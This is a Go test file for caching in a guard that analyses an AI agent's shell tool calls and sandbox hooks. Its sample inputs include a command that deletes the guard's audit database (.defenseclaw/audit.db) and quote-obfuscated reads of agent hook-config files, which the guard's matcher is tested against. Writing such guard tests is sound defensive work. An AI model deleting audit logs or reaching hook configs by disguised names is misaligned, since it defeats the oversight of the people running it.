// (trustedBashCommandInput), and arguments under 64 KB were decoded in full
// each time. The answer of arguments from a few hundred bytes is
// remembered; it is the answer of the decode, for valid and invalid
// arguments alike (substrate-1 GAP-1028).
func TestGAP1028CommandFieldOfAMidSizeCallIsDecodedOnce(t *testing.T) {
	command := "for USER in a b; do " + strings.Repeat("f0(){ touch out; }; f0; ", 300) + "done"
	encoded, err := json.Marshal(command)
	if err != nil {
		t.Fatal(err)
	}
	cases := []string{
		`{"command":` + string(encoded) + `}`,
		`{"command":` + string(encoded) + `,"description":"x"}`,
		`{"description":` + string(encoded) + `}`,
		`{"command":` + string(encoded) + `,"command":"ls"}`,
		`{"command":` + string(encoded) + `,`,
		`[` + string(encoded) + `]`,
		`{"command":` + string(encoded) + `} trailing`,
	}
	for _, raw := range cases {
		wantCommand, wantFound, wantValid := decodeTrustedTopLevelCommandField(json.RawMessage(raw))
		for range 2 {
			command, found, valid := trustedTopLevelCommandField(json.RawMessage(raw))
			if command != wantCommand || found != wantFound || valid != wantValid {
				t.Fatalf("%.40q: remembered answer (%d bytes, %v, %v), decode (%d bytes, %v, %v)", raw, len(command), found, valid, len(wantCommand), wantFound, wantValid)
			}
		}
	}
	raw := json.RawMessage(cases[0])
	trustedTopLevelCommandField(raw)
	if allocs := testing.AllocsPerRun(5, func() { trustedTopLevelCommandField(raw) }); allocs > 0 {
		t.Fatalf("a repeated read of %d bytes of arguments allocates %.0f times: decoded again", len(raw), allocs)
	}
}

// TestGAP1028GuestReadingIsAnalyzedOncePerHook: a hook dispatches one sandbox
// call many times, and each dispatch read the call placed in the guest's
// folder (sandboxGuestPlacedInput) afresh, its placed children included, up
// to about fifty analyses of the same input a hook. The reading is kept for
// the hook (guestReadingMemo): a repeat costs a lookup, not another analysis,
// gives the same facts, and a caller's append never reaches another caller's
// facts (substrate-1 GAP-1028).
func TestGAP1028GuestReadingIsAnalyzedOncePerHook(t *testing.T) {
	var b strings.Builder
	b.WriteString("cd .cache; ")
	for b.Len() < 1<<10 {
		b.WriteString("touch out.txt; ")
	}
	b.WriteString("rm .defenseclaw/audit.db")
	command := b.String()
	request := trustedActionRequest{Input: actionfacts.Input{Tool: "shell", Command: command, CWD: "/work", ActiveHome: "/home/alice"},
		SandboxGuestCWD: "/home/alice/project", guestMemo: &guestReadingMemo{}}
	facts := actionfacts.Analyze(request.Input)
	guest, ok := sandboxGuestPlacedInput(request, facts)
	if !ok {
		t.Fatal("the call has no guest reading")
	}
	want := actionfacts.Analyze(guest)
	wantChildren, wantCandidates, wantCut := sandboxGuestPlacedChildren(nil, guest, want)
	for range 2 {
		withSandboxGuestFolderTier(nil, request, facts)
		children, candidates, cut := sandboxGuestPlacedChildren(request.guestMemo, guest, want)
		if !reflect.DeepEqual(children, wantChildren) || !reflect.DeepEqual(candidates, wantCandidates) || cut != wantCut {
			t.Fatal("a repeated guest reading gives other placed children")
		}
	}
	if got := request.guestMemo.analyze(guest); !reflect.DeepEqual(got, want) {
		t.Fatal("a repeated guest reading gives other facts")
	}
	first := request.guestMemo.analyze(guest)
	if len(first.Paths) == 0 {
		t.Fatal("the guest reading names no path")
	}
	first.Paths = append(first.Paths, actionfacts.PathFact{Value: "changed"})
	first.Paths[0].Value = first.Paths[0].Value + "-changed"
	if again := request.guestMemo.analyze(guest); !reflect.DeepEqual(again, want) {
		t.Fatal("a caller's change reached another caller's guest reading")
	}
	analysis := testing.AllocsPerRun(5, func() { actionfacts.Analyze(guest) })
	repeat := testing.AllocsPerRun(5, func() {
		withSandboxGuestFolderTier(nil, request, facts)
		sandboxGuestPlacedChildren(request.guestMemo, guest, want)
	})
	if repeat > analysis/4 {
		t.Fatalf("a repeated guest reading allocates %.0f times, an analysis %.0f: the call is analyzed again", repeat, analysis)
	}
}

// TestGAP1028HookConfigQuoteReplacerIsBuiltOnce: the sandbox hook-config
// guard asks sandboxStatementMayNameHookConfig about every placed statement
// (710 a hook on a long loop of declarations and calls). The answer for a
// plain statement that names no hook file allocates nothing; the quote
// replacer it reads is built once, not per statement (substrate-1 GAP-1028).
func TestGAP1028HookConfigQuoteReplacerIsBuiltOnce(t *testing.T) {
	for _, tc := range []struct {
		statement string
		want      bool
	}{
		{"echo step0 > out.txt", false},
		{"f12x", false},
		{`cat .claude/sett"ings.js"on`, true},
		{`cat .cursor/'hooks'.json`, true},
		{"cat hooks.json", true},
	} {
		if got := sandboxStatementMayNameHookConfig(tc.statement); got != tc.want {
			t.Fatalf("sandboxStatementMayNameHookConfig(%q) = %v, want %v", tc.statement, got, tc.want)
		}
	}
	for _, statement := range []string{"echo step0 > out.txt", "f12x"} {
		if allocs := testing.AllocsPerRun(200, func() { _ = sandboxStatementMayNameHookConfig(statement) }); allocs != 0 {
			t.Fatalf("%q: %.0f allocations a statement, want 0 (a replacer built per statement)", statement, allocs)
		}
	}
}
